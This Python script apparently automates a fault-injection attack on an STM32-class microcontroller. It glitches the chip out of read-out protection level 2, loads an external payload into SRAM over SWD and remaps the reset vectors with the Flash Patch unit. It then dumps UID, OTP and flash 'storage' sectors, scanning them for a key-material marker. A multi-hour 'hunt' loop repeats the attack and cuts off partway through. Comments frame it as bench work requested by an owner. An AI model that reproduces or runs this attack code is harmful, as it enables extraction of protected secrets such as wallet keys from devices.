#!/usr/bin/env python
"""jg_3b_run.py - Joe Grand's 3b flow with HIS payload, as written up in storage-sim/joe-fpb-approach.md.

One downgrade land is held powered, and on that one land the document's six steps are run in order:
  1. downgrade glitch -> the debug port answers;
  2. payload_f2.bin (byte-identical to notebooks/bin/payload_f2.bin in his repository, SHA-256 d183ff97...) is
     written to 0x20000000 over SWD and read back;
  3. SYSRESETREQ with BOOT0 high -> the chip boots from SRAM (pin 28 floats high) -> the payload's _stage1 arms
     the FPB. Host sends 0x55 (the payload autobauds on it) -> "Executing payload: stage 1!";
  4. the debugger is released fully: DEMCR = 0 and C_DEBUGEN = 0, close, ST-Link USB reset - as fpb_jg_dump.py does
     (in his flow the J-Link is closed before the power cycle, so C_DEBUGEN is 0 at his flash-boot reset too);
  5. BOOT0 low + an NRST pulse -> flash-boot row -> the FPB is to redirect the reset into _stage2 -> 0x55 ->
     "Executing payload: stage 2!";
  6. reads over the payload's CMD_READCRC (0x04): SRAM (known content), UID, OTP, the two storage sectors.
     Read-only; nothing is written to flash or the option bytes.

WHAT IS ADDED (the earlier attempts at step 5 - 11-16, 11-28 twice, 11-30 - never took these):
  - after every reset: the FPB registers (FP_CTRL, FP_REMAP, FP_COMP0/1), the boot row (SYSCFG_MEMRMP), the core
    (PC / SP / LR / xPSR), whether the payload is still intact in SRAM, whether USART1 was configured;
  - on the land: the option bytes at 0x1FFFC000 over SWD (readable = protection hardware at Level 1, PM0059 Table 8);
  - CONTROL (if step 5 is silent): with the FPB armed, an NRST in the SRAM row (BOOT0 high) - does the remap
    start _stage2 there? Then the payload's protocol on SRAM, and one 4-byte flash read (expected to be refused
    in the SRAM-boot context by PM0059: "no access ... while booting from RAM");
  - VARIANT (ours, not Grand's; if step 5 is silent): the remap our own earlier stage 1 used on 2026-11-15, when
    stage 2 DID start in the flash-boot row on the RDP2 chip then on the bench: TWO comparators (0x00000000 for
    the stack pointer and 0x00000004 for the program counter) and a two-word table in unused SRAM. His payload is
    not changed; eight SRAM bytes and four FPB registers are. Then step 5 again.

Never: a flash or option-byte write, the Pico's BOOT1 line driven high, tio1/tio2 driven (they are on the UART
lines). BOOT0 goes low only at step 5 and is put back high at the end.
After a stage-2 greeting or a successful read of UID/OTP/flash the target is left POWERED in that state until
glitch-results/jg3b.stop appears (or HOLD_MAX_S); otherwise it is powered off.

Env: UP_TO(3) = the part to stop after, holding the land powered for confirmation (owner, 21:38: "in parts and
       confirm each part before moving on"): 1 downgrade landed; 2 his payload in SRAM, verified; 3 the payload
       boots from SRAM after a warm reset and greets; 5 the flash-boot row; 6 the reads.
     WINDOWS(20080-20300,20390-20450,21180-21800,24880-25060) STEP(5) REPS(9,10,11,12) MAXSHOTS(700)
     CONTROL(1) VARIANT(1) HOLD_MAX_S(1200) DUMP_SECTORS(1)
Run (from storage-sim, so the live window shows it):
  ./livewrap.sh glitch-results/<date>_jg3b.log /home/tdaly/.cwvenv/bin/python -u jg_3b_run.py
Stop: kill -INT <pid> (the cleanup runs) or touch glitch-results/jg3b.stop (ends a hold).
End state normally: BOOT0 high, feed CUT, crowbar off, target off.
"""
import os, sys, time, signal, struct, traceback, zlib
import chipwhisperer as cw
import fpb_jg_dump as J
import boot1_float as F
import romstub_run as R
import bl_entry_test as B
R.LA=0
try: signal.signal(signal.SIGINT,signal.default_int_handler)
except Exception: pass

WIN=os.environ.get('WINDOWS','20080-20300,20390-20450,21180-21800,24880-25060')
STEP=int(os.environ.get('STEP','5'))
REPS=[int(x) for x in os.environ.get('REPS','9,10,11,12').split(',') if x.strip()]
MAXSHOTS=int(os.environ.get('MAXSHOTS','700')); HOLDMAX=float(os.environ.get('HOLD_MAX_S','1200'))
CONTROL=int(os.environ.get('CONTROL','1')); VARIANT=int(os.environ.get('VARIANT','1'))
UP_TO=int(os.environ.get('UP_TO','3'))      # the part to stop after (owner, 21:38: "in parts and confirm each part before moving on"): 1 downgrade; 2 payload loaded; 3 reboot into the payload; 5 flash-boot row; 6 reads; DUMP=int(os.environ.get('DUMP_SECTORS','1'))
DUMP=int(os.environ.get('DUMP_SECTORS','1'))         # read the two storage sectors (16 KB each) once UID and OTP have come back
STOPF='glitch-results/jg3b.stop'
NRST=J.NRST; NRST_DELAY=0.05
SRAM=0x20000000
FP_CTRL,FP_REMAP,FP_COMP0,FP_COMP1=0xE0002000,0xE0002004,0xE0002008,0xE000200C
DHCSR,DEMCR,VTOR=0xE000EDF0,0xE000EDFC,0xE000ED08
RCC_CR,RCC_CFGR,RCC_AHB1ENR,RCC_APB2ENR=0x40023800,0x40023808,0x40023830,0x40023844
SYSCFG_MEMRMP,OPTCR=0x40013800,0x40023C14
AMODER=0x40020000; USART1_CR1,USART1_BRR=0x4001100C,0x40011008
GPIOB_MODER,GPIOB_IDR=0x40020400,0x40020410
REMAP_TBL=0x20010000                 # outside the payload (0x20000000-0x200007F8) and its stack (top 0x20001000)
UID_ADDR,OTP_ADDR=0x1FFF7A10,0x1FFF7860
SECTORS=(('storage_s2',0x08008000,0x4000),('storage_s3',0x0800C000,0x4000))
STAMP=time.strftime('%Y%m%d_%H%M%S')
KEEP=[False]                          # a state worth holding powered

def h(v): return 'unreadable' if v is None else f'0x{v:08x}'
def windows():
    out=[]
    for part in WIN.split(','):
        a,b=(int(x) for x in part.split('-'))
        out+=[(e,f'{a}-{b}') for e in range(a,b+1,STEP)]
    return out
def where(pc):
    if pc is None: return 'no PC'
    p=pc&0xFFFFFFFE
    return ('the SYSTEM MEMORY (ROM)' if 0x1FFF0000<=p<0x1FFF8000 else 'main flash' if 0x08000000<=p<0x08100000
            else 'SRAM' if 0x20000000<=p<0x20020000 else 'AN ALL-ONES ADDRESS (sent to 0xFFFFFFFE)' if p==0xFFFFFFFE else f'0x{p:08x}')

# =====================================================================================================================
# The rig. Every device call is a method here, so an offline fake can replace the class and run the same flow.
# =====================================================================================================================
class Rig:
    def __init__(self): self.scope=None; self.ser=None; self.nmiss=0; self.scope_ok=False
    def open(self):
        self.ser=J.ser_open(); self.ser.timeout=0.05; self.ser.write_timeout=0.5
        F.ser=None; F.scope=None
        self.scope=cw.scope(); self.scope.clock.clkgen_freq=100e6                 # clkgen FIRST
        self.scope_ok=True
        for _ in range(30):
            if self.scope.clock.adc_locked: break
            time.sleep(0.2)
        try: self.scope.clock.adc_src='clkgen_x1'; self.scope.clock.reset_adc(); time.sleep(0.3)
        except Exception: pass
        self.scope.adc.samples=24400; self.scope.adc.offset=0; self.scope.adc.basic_mode='rising_edge'; self.scope.adc.decimate=10; self.scope.adc.timeout=0.5
        g=self.scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
        g.width=40; g.offset=-45
        self.scope.io.glitch_lp=True; self.scope.io.glitch_hp=False
        self.scope.trigger.triggers='tio3'; self.scope.io.tio3='high_z'
        self.scope.io.tio1='high_z'; self.scope.io.tio2='high_z'; self.scope.io.tio3='high_z'; setattr(self.scope.io,NRST,'high_z')
        J.feed(cut=True); J.boot0(high=True)
        self.power(False); time.sleep(0.3)
        F.ser=self.ser; F.scope=self.scope
    def power(self,on):
        if not self.scope_ok: return
        setattr(self.scope.io,NRST,'high_z'); self.scope.io.target_pwr=bool(on)
    def close(self):
        try: J.boot0(high=True)
        except Exception as e: print(f'[!] cleanup (BOOT0): {type(e).__name__} {e}',flush=True)
        try: J.feed(cut=True)
        except Exception as e: print(f'[!] cleanup (feed): {type(e).__name__} {e}',flush=True)
        if self.scope_ok:
            try: self.scope.io.glitch_lp=False; self.scope.io.glitch_hp=False
            except Exception: pass
            if not KEEP[0]:
                try: self.power(False)
                except Exception: pass
        if not KEEP[0]:
            try: self.ser.close()
            except Exception: pass
            if self.scope_ok:
                try: self.scope.dis()
                except Exception: pass
    def control_clean_boot(self):
        """Power on with no glitch: must not answer the bootloader and must not let SWD attach (true RDP2)."""
        self.power(False); time.sleep(0.3); self.power(True); time.sleep(0.05)
        ok,rx,n=B.bl_sync(self.ser,tries=1,wait=0.08)
        att=(J.swd_try() is not None)
        return ok,att
    def anchor(self): J.sig_anchor('vcap')
    def shot(self,ext,rep):
        """One power cycle with one crowbar pulse. Returns True if the trigger fired."""
        setattr(self.scope.io,NRST,'high_z'); self.scope.io.target_pwr=False; time.sleep(J.OFF_MS/1000.)
        J.sig_arm(); self.scope.glitch.repeat=rep; self.scope.glitch.ext_offset=ext
        self.scope.arm(); self.scope.io.target_pwr=True
        try: missed=self.scope.capture()          # True = it timed out, i.e. no trigger
        except Exception: missed=True
        if missed: self.nmiss+=1
        time.sleep(0.03)
        return not missed
    def swd_poll(self):
        try: return (J.swd_try() is not None)
        except Exception: return False
    def attach(self):
        if J._dev is not None: return True
        try: return bool(R.swd_attach())
        except Exception as e: print(f'    [.] SWD attach: {type(e).__name__}: {e}',flush=True); return False
    def fresh(self):
        """A new SWD session (the old object is dropped); attaches with retries if the port needs it."""
        try:
            if J.swd_try() is not None: return True
        except Exception: pass
        return self.attach()
    def release(self): J.swd_release()
    def clear_debugen(self):
        """What fpb_jg_dump.py does before releasing: DEMCR = 0 and C_DEBUGEN = 0 with the debug key."""
        r1=self.wr(DEMCR,0); r2=self.wr(DHCSR,0xA05F0000)
        print(f'    DEMCR -> {h(self.rd(DEMCR))};  DHCSR -> {h(self.rd(DHCSR))} (C_DEBUGEN = {0 if self.rd(DHCSR) is None else self.rd(DHCSR)&1})',flush=True)
        return r1 and r2
    def rd(self,a):
        try: return J._dev.get_mem32(a)
        except Exception as e: return None
    def wr(self,a,v):
        try: J._dev.set_mem32(a,v); return True
        except Exception: return False
    def mem(self,a,n):
        out=b''
        for i in range(0,n,4):
            v=self.rd(a+i)
            if v is None: break
            out+=struct.pack('<I',v)
        return out[:n]
    def setmem(self,a,data):
        for i in range(0,len(data),4): self.wr(a+i,struct.unpack('<I',data[i:i+4].ljust(4,b'\0'))[0])
    def sysreset(self): J.sysreset()
    def nrst(self):
        setattr(self.scope.io,NRST,'gpio_low'); time.sleep(NRST_DELAY); setattr(self.scope.io,NRST,'high_z')
    def boot0(self,high): J.boot0(high)
    def uart(self,out=b'\x55',wait=0.12,n=4096):
        self.ser.reset_input_buffer(); self.ser.write(out); self.ser.flush(); time.sleep(wait); return self.ser.read(n)
    def rx(self,wait=0.05,n=4096):
        """Read what has arrived; unlike uart() it does not clear the input first."""
        time.sleep(wait); return self.ser.read(n)
    def greet(self,want,tries=8,wait=0.12):
        got=b''
        for i in range(tries):
            got+=self.uart(b'\x55',wait)
            if want in got: break
        return got
    def core(self): return R.core_regs()
    def read(self,addr,length,timeout):
        old=self.ser.timeout; self.ser.timeout=1.0                   # 256-byte blocks need it (fpb_jg_dump.py)
        try: return J.read_retry(self.ser,addr,length,timeout=timeout)
        finally: self.ser.timeout=old
    def hold(self,why):
        KEEP[0]=True
        print(f'[=] HOLDING this state ({why}): target powered, BOOT0 as it was, nothing fired.\n'
              f'    End with:  touch {STOPF}   (or it ends by itself after {HOLDMAX/60:.0f} min)',flush=True)
        try: self.ser.timeout=1.0
        except Exception: pass
        t0=time.monotonic()
        while time.monotonic()-t0<HOLDMAX and not os.path.exists(STOPF): time.sleep(2)
        print('[=] hold ended: powering the target off (the land goes with the power).',flush=True)
        KEEP[0]=False

# =====================================================================================================================
# The flow
# =====================================================================================================================
def fpb_regs(r): return {'FP_CTRL':r.rd(FP_CTRL),'FP_REMAP':r.rd(FP_REMAP),'FP_COMP0':r.rd(FP_COMP0),'FP_COMP1':r.rd(FP_COMP1)}
def armed(f): return bool(f['FP_CTRL'] is not None and f['FP_CTRL']&1)

def look(r,tag,payload):
    """The state after a reset. Reads only, in this order: debug and core registers first; then, to read the
    peripherals, their clocks are switched on (two RCC bits). The core is halted for its registers, then resumed."""
    if not r.attach():
        print(f'  [{tag}] SWD does not attach: no look',flush=True); return {}
    d={}
    d['DHCSR']=r.rd(DHCSR); d.update(fpb_regs(r)); d['OPTCR']=r.rd(OPTCR); d['VTOR']=r.rd(VTOR)
    d['RCC_CR']=r.rd(RCC_CR); d['RCC_CFGR']=r.rd(RCC_CFGR); d['RCC_AHB1ENR']=r.rd(RCC_AHB1ENR); d['RCC_APB2ENR']=r.rd(RCC_APB2ENR)
    d['payload']=r.mem(SRAM,len(payload))
    r.wr(RCC_AHB1ENR,(d['RCC_AHB1ENR'] or 0)|0x00000003); r.wr(RCC_APB2ENR,(d['RCC_APB2ENR'] or 0)|0x00004001); time.sleep(0.01)
    d['MEMRMP']=r.rd(SYSCFG_MEMRMP); d['USART1_CR1']=r.rd(USART1_CR1); d['USART1_BRR']=r.rd(USART1_BRR); d['AMODER']=r.rd(AMODER)
    d['PB2']=r.rd(GPIOB_IDR); d['GPIOB_MODER']=r.rd(GPIOB_MODER)
    halted,regs=r.core(); d['halted']=halted; d['regs']=regs
    dh=d['DHCSR']
    print(f'  [{tag}] FP_CTRL {h(d["FP_CTRL"])}  FP_REMAP {h(d["FP_REMAP"])}  FP_COMP0 {h(d["FP_COMP0"])}  FP_COMP1 {h(d["FP_COMP1"])}'
          f'   -> FPB {"ARMED" if armed(d) else "not armed"}',flush=True)
    print(f'  [{tag}] option register {h(d["OPTCR"])};  boot row SYSCFG_MEMRMP {h(d["MEMRMP"])} ({F.mode(d["MEMRMP"])});  VTOR {h(d["VTOR"])}',flush=True)
    print(f'  [{tag}] payload in SRAM: {"INTACT" if d["payload"]==payload else ("CHANGED (first 16 bytes "+d["payload"][:16].hex()+")" if d["payload"] else "UNREADABLE")}',flush=True)
    print(f'  [{tag}] RCC_CR {h(d["RCC_CR"])}  RCC_CFGR {h(d["RCC_CFGR"])}  AHB1ENR {h(d["RCC_AHB1ENR"])}  APB2ENR {h(d["RCC_APB2ENR"])}'
          f'   (the payload switches on GPIOA = bit 0 of AHB1ENR and USART1 = bit 4 of APB2ENR)',flush=True)
    print(f'  [{tag}] USART1 CR1 {h(d["USART1_CR1"])}  BRR {h(d["USART1_BRR"])}  GPIOA_MODER {h(d["AMODER"])}  pin 28 (PB2) = '
          f'{"?" if d["PB2"] is None else d["PB2"]>>2&1}',flush=True)
    if halted:
        pc=regs.get('PC')
        print(f'  [{tag}] core halted: PC {h(pc)} -> {where(pc)};  SP {h(regs.get("SP"))};  LR {h(regs.get("LR"))};  xPSR {h(regs.get("xPSR"))}',flush=True)
    else: print(f'  [{tag}] core could not be halted; DHCSR {h(dh)}',flush=True)
    return d

def step1(r):
    """The downgrade glitch until the debug port answers."""
    print('[.] (1) downgrade glitch until the debug port answers ...',flush=True)
    ok,att=r.control_clean_boot()
    print(f'[.] CONTROL, power cycle without a glitch: bootloader answers = {"YES" if ok else "no"};  SWD attaches = {"YES" if att else "no"}',flush=True)
    if att: print('[!] SWD attaches without a glitch: not starting from RDP2 - stopping here.',flush=True); return None
    r.anchor()
    exts=windows(); k=len(REPS); t0=time.monotonic()
    for shot in range(1,MAXSHOTS+1):
        ext,win=exts[(shot-1)//k%len(exts)]; rep=REPS[(shot-1)%k]
        fired=r.shot(ext,rep)
        if not r.swd_poll():
            if shot%50==0:
                el=time.monotonic()-t0
                print(f'    ...{shot} shots in {el/60:.1f} min, trigger missed {r.nmiss}, no land yet',flush=True)
            continue
        o=r.rd(OPTCR)
        print(f'[+] (1) LAND on shot {shot}: window {win}, ext {ext} ({ext/100:.2f} us), REPEAT {rep} ({rep*10} ns), trigger missed {r.nmiss};'
              f' option register {h(o)} (RDP byte {"?" if o is None else f"0x{o>>8&0xFF:02x}"})',flush=True)
        ob0,ob1=F.probe(0x1FFFC000),F.probe(0x1FFFC008)
        print(f'    option bytes over SWD: 0x1FFFC000 {ob0};  0x1FFFC008 {ob1}   (PM0059 Table 8: readable at Level 1, refused at Level 2)',flush=True)
        if not r.attach(): print('[!] SWD lost after the probes - stopping.',flush=True); return None
        return {'ext':ext,'rep':rep,'win':win,'shot':shot,'optcr':o}
    print(f'[!] no land in {MAXSHOTS} shots.',flush=True); return None

def step2(r,payload):
    """Write, read back, rewrite whatever differs, read back again (up to five passes). A first run on 2026-12-01
    lost the first 16 bytes of the image on a session that had just seen two refused reads; so: fresh session first."""
    r.fresh(); r.rd(SRAM)
    diff=list(range(len(payload)))
    for attempt in range(1,6):
        for i in range(0,len(payload),4):
            if any(i<=d<i+4 for d in diff): r.wr(SRAM+i,struct.unpack('<I',payload[i:i+4].ljust(4,b'\0'))[0])
        time.sleep(0.05)
        back=r.mem(SRAM,len(payload))
        diff=[i for i in range(len(payload)) if i>=len(back) or back[i]!=payload[i]]
        if diff:
            first=' '.join('%#x'%d for d in diff[:8])
            print(f'    write {attempt}: {len(diff)} bytes differ (first: {first})',flush=True)
        else:
            print(f'    write {attempt}: readback MATCHES byte for byte',flush=True)
            break
    verdict='readback MATCHES byte for byte' if not diff else 'readback DIFFERS'
    print(f'[{"+" if not diff else "!"}] (2) his payload ({len(payload)} B) in SRAM at 0x20000000: {verdict}',flush=True)
    return not diff

def reset_and_greet(r,how,want,tag,quiet=False):
    """`how` = 'sysreset' (through the debugger) or 'nrst' (the pin). Then 0x55 until the payload answers."""
    if how=='sysreset': r.sysreset()
    else: r.nrst()
    time.sleep(0.15)
    got=r.greet(want)
    hit=want in got
    if not quiet or not hit: print(f'[{"+" if hit else "!"}] {tag}: {"YES" if hit else "no"} - received {got!r}',flush=True)
    return hit,got

def step3(r,payload):
    print('[.] (3) SYSRESETREQ with BOOT0 high -> SRAM boot -> _stage1 arms the FPB; 0x55 -> greeting ...',flush=True)
    hit,_=reset_and_greet(r,'sysreset',b'stage 1','(3) the payload boots from SRAM and greets')
    if not r.fresh(): print('[!] SWD does not attach after the reset.',flush=True); return False
    f=fpb_regs(r); d=look(r,'after step 3',payload)
    ok=hit and armed(f) and d.get('payload')==payload
    print(f'[{"+" if ok else "!"}] (3) RESULT: payload greets = {hit}; FPB armed = {armed(f)}; payload intact = {d.get("payload")==payload}',flush=True)
    return ok

def step4(r):
    print('[.] (4) releasing the debugger fully: DEMCR = 0 and C_DEBUGEN = 0, close, ST-Link USB reset (as fpb_jg_dump.py does) ...',flush=True)
    if r.attach(): r.clear_debugen()
    r.release()

def step5(r,payload,tag='(5)',variant=False):
    r.boot0(high=False)
    hit,_=reset_and_greet(r,'nrst',b'stage 2',f'{tag} BOOT0 low + NRST -> flash-boot row -> 0x55 -> "stage 2"')
    d=look(r,f'after {tag}',payload)
    r.boot0(high=True)
    return hit,d

def step6(r,payload):
    """Reads over the payload's protocol. SRAM first (known content), then the non-volatile areas."""
    out={}
    try:
        d=r.read(SRAM,64,3); out['sram']=(d==payload[:64])
        print(f'[{"+" if out["sram"] else "!"}] (6) CMD_READCRC of SRAM 0x20000000, 64 B: {"MATCHES the payload" if out["sram"] else "DIFFERS: "+d.hex()}',flush=True)
    except Exception as e:
        out['sram']=False; print(f'[!] (6) CMD_READCRC of SRAM failed: {type(e).__name__}: {e}',flush=True)
    got=r.uart(b'',0.2);
    if got: print(f'    UART afterwards: {got!r}',flush=True)
    for name,addr,length in (('uid',UID_ADDR,12),('otp',OTP_ADDR,32)):
        try:
            d=r.read(addr,length,6); out[name]=d
            print(f'[+] (6) {name} @0x{addr:08x}, {length} B, CRC-checked: {d.hex(" ")}',flush=True)
            open(f'glitch-results/jg3b_{STAMP}_{name}.bin','wb').write(d)
        except Exception as e:
            out[name]=None; print(f'[!] (6) {name} @0x{addr:08x} failed: {type(e).__name__}: {e}',flush=True)
            got=r.uart(b'',0.3)
            if got: print(f'    UART afterwards: {got!r}',flush=True)
    if out.get('uid') is not None and DUMP:
        for name,addr,length in SECTORS:
            try:
                d=r.read(addr,length,40); out[name]=d
                open(f'glitch-results/jg3b_{STAMP}_{name}_{addr:08x}.bin','wb').write(d)
                mk=d.find(bytes.fromhex('02003c00'))
                print(f'[+] (6) {name} @0x{addr:08x}, {length} B, CRC-checked: {sum(1 for b in d if b!=0xFF)} bytes not 0xFF;'
                      f' key-material marker 02 00 3C 00 {("at +0x%x" % mk) if mk>=0 else "not present"}'
                      f' -> glitch-results/jg3b_{STAMP}_{name}_{addr:08x}.bin',flush=True)
            except Exception as e:
                out[name]=None; print(f'[!] (6) {name} @0x{addr:08x} failed: {type(e).__name__}: {e}',flush=True)
                got=r.uart(b'',0.3)
                if got: print(f'    UART afterwards: {got!r}',flush=True)
                break
    return out

def control_sram_row(r,payload):
    """CONTROL (not a step of the document): with the FPB armed, a reset in the SRAM row. Does the remap start _stage2?"""
    print('\n[.] CONTROL: BOOT0 high + NRST (the SRAM row) with the FPB armed: does the remap start _stage2 here?',flush=True)
    hit,_=reset_and_greet(r,'nrst',b'stage 2','CONTROL stage 2 in the SRAM row')
    if hit:
        try:
            d=r.read(SRAM,64,3); print(f'[{"+" if d==payload[:64] else "!"}] CONTROL the protocol on SRAM, 64 B: {"MATCHES" if d==payload[:64] else "DIFFERS"}',flush=True)
        except Exception as e: print(f'[!] CONTROL the protocol on SRAM failed: {type(e).__name__}: {e}',flush=True)
        try:
            d=r.read(0x08000000,4,4); print(f'[+] CONTROL a 4-byte read of flash 0x08000000 from the SRAM-boot row: {d.hex(" ")}',flush=True)
        except Exception as e:
            print(f'[!] CONTROL a 4-byte read of flash 0x08000000 from the SRAM-boot row: refused ({type(e).__name__}: {e})',flush=True)
            got=r.uart(b'',0.3)
            if got: print(f'    UART afterwards: {got!r}',flush=True)
    look(r,'after the CONTROL',payload)

def variant_two_vectors(r,payload):
    """VARIANT (ours): the remap of 2026-11-15 - two comparators and a two-word table - then step 5 again."""
    print('\n[.] VARIANT (ours, not Grand\'s): FP_COMP0 -> 0x00000000 and FP_COMP1 -> 0x00000004, both remapped to a two-word table at'
          f' 0x{REMAP_TBL:08X} (SP = the payload\'s own first word, PC = its word at 0x20 = _stage2+1). His payload is not touched.',flush=True)
    if not r.attach(): print('[!] SWD does not attach - no variant.',flush=True); return False,None
    v=r.mem(SRAM,0x24)
    if len(v)<0x24: print(f'[!] cannot read the payload\'s vector table ({v.hex()}) - no variant.',flush=True); return False,None
    table=v[0:4]+v[0x20:0x24]
    r.setmem(REMAP_TBL,table)
    field=REMAP_TBL-SRAM                 # FP_REMAP holds the BYTE offset in SRAM (MEASURED 21:58: 0x800 -> 0x20000800, 0x10000 -> 0x20010000; bit 29 reads as 1)
    r.wr(FP_REMAP,field); r.wr(FP_COMP0,0x00000001); r.wr(FP_COMP1,0x00000005); r.wr(FP_CTRL,3)
    f=fpb_regs(r); back=r.mem(REMAP_TBL,8)
    print(f'    written: table {table.hex(" ")} (read back {back.hex(" ")});  FP_CTRL {h(f["FP_CTRL"])}  FP_REMAP {h(f["FP_REMAP"])}'
          f'  FP_COMP0 {h(f["FP_COMP0"])}  FP_COMP1 {h(f["FP_COMP1"])}',flush=True)
    ok=armed(f) and back==table and (f['FP_REMAP'] or 0)==(field|0x20000000) and f['FP_COMP0']==1 and f['FP_COMP1']==5
    if not ok: print('[!] the registers did not take these values - not resetting into the flash row.',flush=True)
    return ok,f

def run(r):
    payload=open(J.PAYLOAD,'rb').read()
    sha=zlib.crc32(payload)
    print(f'[.] Joe Grand\'s 3b flow with his payload: {J.PAYLOAD} ({len(payload)} B, CRC32 {sha:08x}); windows {WIN} step {STEP}; REPEAT {"+".join(str(x) for x in REPS)};'
          f' CONTROL {CONTROL}; VARIANT {VARIANT}; UP_TO part {UP_TO}.  {time.strftime("%F %T")}',flush=True)
    r.open()
    land=step1(r)
    if land is None: return
    KEEP[0]=True                                     # from here a crash must not throw the land away
    if UP_TO<2:
        print('[=] PART 1 is as far as UP_TO goes: the debug port answers; the land is held for confirmation.',flush=True); r.hold('part 1: downgrade landed'); return
    if not step2(r,payload): print('[!] the payload did not verify - stopping (state held).',flush=True); r.hold('payload verify failed'); return
    if UP_TO<3:
        print('[=] PART 2 is as far as UP_TO goes: his payload is in SRAM, verified; the land is held for confirmation.',flush=True); r.hold('part 2: payload loaded'); return
    if not step3(r,payload): print('[!] step 3 did not pass - stopping (state held).',flush=True); r.hold('step 3 did not pass'); return
    if UP_TO<5:
        print('[=] PART 3 is as far as UP_TO goes: the payload boots from SRAM after a warm reset and greets; the land is held for confirmation.',flush=True); r.hold('part 3: the payload survives a reboot'); return
    step4(r)
    hit,d=step5(r,payload)
    if hit:
        try: step6(r,payload)
        except Exception: traceback.print_exc()
        r.hold('stage 2 greeted in the flash-boot row')
        return
    print(f'[!] (5) RESULT: stage 2 did not greet in the flash-boot row with his payload.',flush=True)
    if CONTROL: control_sram_row(r,payload)
    if VARIANT:
        ok,f=variant_two_vectors(r,payload)
        if ok:
            r.release()
            hit,d=step5(r,payload,tag='(5, two-vector remap)',variant=True)
            if hit:
                try: step6(r,payload)
                except Exception: traceback.print_exc()
                r.hold('stage 2 greeted in the flash-boot row with the two-vector remap')
                return
    KEEP[0]=False
    print('[=] no stage 2 in the flash-boot row today. The target is powered off; the land goes with it.',flush=True)

# =====================================================================================================================
# THE HUNT: many lands, each taken through the whole flow, each tested where it matters - a CPU read of the
# non-volatile areas from his stage 2 running in the FLASH-BOOT ROW.
# =====================================================================================================================
HUNT=os.environ.get('HUNT','0')=='1'; MAXLANDS=int(os.environ.get('MAXLANDS','400')); HUNT_HOURS=float(os.environ.get('HUNT_HOURS','8'))
READS=(('uid',UID_ADDR,12),('otp',OTP_ADDR,32),('flash_0x08000000',0x08000000,16),('storage_0x08008000',0x08008000,16))
def one_land(r,t0):
    """Power cycles with one glitch until the debug port answers. Returns the land's facts, or None."""
    exts=windows(); k=len(REPS); landed=False
    for shot in range(1,MAXSHOTS+1):
        r.nshots+=1
        ext,win=exts[(r.nshots-1)//k%len(exts)]; rep=REPS[(r.nshots-1)%k]
        r.shot(ext,rep)
        if not r.swd_poll():
            if shot%200==0: print(f'    ...{shot} shots this land, {r.nshots} in all, trigger missed {r.nmiss}; no land yet',flush=True)
            continue
        landed=True; break
    if not landed: return None
    o=r.rd(OPTCR); rc=r.rd(RCC_CR)
    ob=F.probe(0x1FFFC000)
    if not r.attach(): print('    [.] SWD lost after the land - next land.',flush=True); return {}
    rdp='?' if o is None else f'0x{o>>8&0xFF:02x}'; hs='?' if rc is None else f'0x{rc>>8&0xFF:02x}'
    print(f'\n[+] LAND {r.nlands+1}: shot {shot} of this land, {r.nshots} in all: window {win}, ext {ext} ({ext/100:.2f} us), REPEAT {rep};'
          f' option register {h(o)} (RDP byte {rdp}); HSICAL {hs}; option bytes over SWD: {ob};  {(time.monotonic()-t0)/60:.0f} min in',flush=True)
    return {'ext':ext,'rep':rep,'win':win,'optcr':o,'rdp':rdp,'hsical':hs,'ob':ob}

def read_once(r,name,addr,length):
    """His stage 2 in the flash-boot row, freshly booted; ONE read command. Returns (verdict, data)."""
    ok,_=reset_and_greet(r,'sysreset',b'stage 2',f'    {name}: stage 2 rebooted in the flash-boot row',quiet=True)
    if not ok: return 'NO STAGE 2',b''
    out=bytes([0x04])+struct.pack('<II',addr,length); want=8+length+4
    buf=r.uart(out,wait=0.08,n=want)                 # sends once, then reads what came in 80 ms
    t0=time.monotonic()
    while buf and len(buf)<want and time.monotonic()-t0<0.8:      # more of the answer still arriving
        c=r.rx(0.05,want-len(buf))
        if not c: break
        buf+=c
    if len(buf)==want and buf[:8]==struct.pack('<II',addr,length) and struct.unpack('<I',buf[8+length:])[0]==zlib.crc32(buf[8:8+length]):
        return 'READ',buf[8:8+length]
    if buf[:8]==struct.pack('<II',addr,length): return ('FAULT (echo, then "Crashed, restart required")' if b'Crashed' in buf else f'NO DATA ({len(buf)} bytes)'),b''
    return f'SILENT ({len(buf)} bytes)',b''

def test_land(r,payload,land):
    """Steps 2 to 6 on one land, with the two-vector remap. Returns the verdicts."""
    v={'stage2_flash_row':False,'reads':{}}
    if not step2(r,payload): v['payload']='not verified'; return v
    r.boot0(high=True)
    hit,_=reset_and_greet(r,'sysreset',b'stage 1','    SRAM boot: the payload greets (stage 1 arms the FPB)',quiet=True)
    v['stage1']=hit
    if not r.fresh(): v['swd']='lost after the SRAM boot'; return v
    ok,f=variant_two_vectors(r,payload)
    v['variant']='set' if ok else 'registers did not take'
    if not ok: return v
    r.boot0(high=False)
    hit,_=reset_and_greet(r,'sysreset',b'stage 2','    FLASH-BOOT ROW: stage 2 greets',quiet=True)
    v['stage2_flash_row']=hit
    if hit:
        for name,addr,length in READS:
            verdict,data=read_once(r,name,addr,length); v['reads'][name]=verdict
            if verdict=='READ': v['data_'+name]=data
            print(f'      {name:<20} {verdict}'+(f': {data.hex(" ")}' if data else ''),flush=True)
    r.boot0(high=True)
    return v

def dump_all(r,payload):
    """A land that reads: take everything the approach asks for - from the FLASH-BOOT ROW, where the read worked."""
    out={}; r.boot0(high=False)
    for name,addr,length in (('uid',UID_ADDR,12),('otp',OTP_ADDR,32),('storage_s2',0x08008000,0x4000),('storage_s3',0x0800C000,0x4000),('flash_head',0x08000000,0x1000)):
        ok,_=reset_and_greet(r,'sysreset',b'stage 2',f'    {name}: stage 2 rebooted',quiet=True)
        if not ok: print(f'    [!] {name}: stage 2 did not greet',flush=True); continue
        try:
            data=r.read(addr,length,60); out[name]=data
            open(f'glitch-results/jg3b_{STAMP}_hunt_{name}_{addr:08x}.bin','wb').write(data)
            print(f'    [+] {name} @0x{addr:08x}, {length} B, CRC-checked -> glitch-results/jg3b_{STAMP}_hunt_{name}_{addr:08x}.bin'
                  + (f': {data.hex(" ")}' if length<=32 else f' ({sum(1 for b in data if b!=0xFF)} bytes not 0xFF)'),flush=True)
        except Exception as e:
            print(f'    [!] {name} @0x{addr:08x} failed: {type(e).__name__}: {e}',flush=True)
    r.boot0(high=True)
    return out

def hunt(r):
    payload=open(J.PAYLOAD,'rb').read(); r.nshots=0; r.nlands=0; kinds={}; rows=[]; t0=time.monotonic()
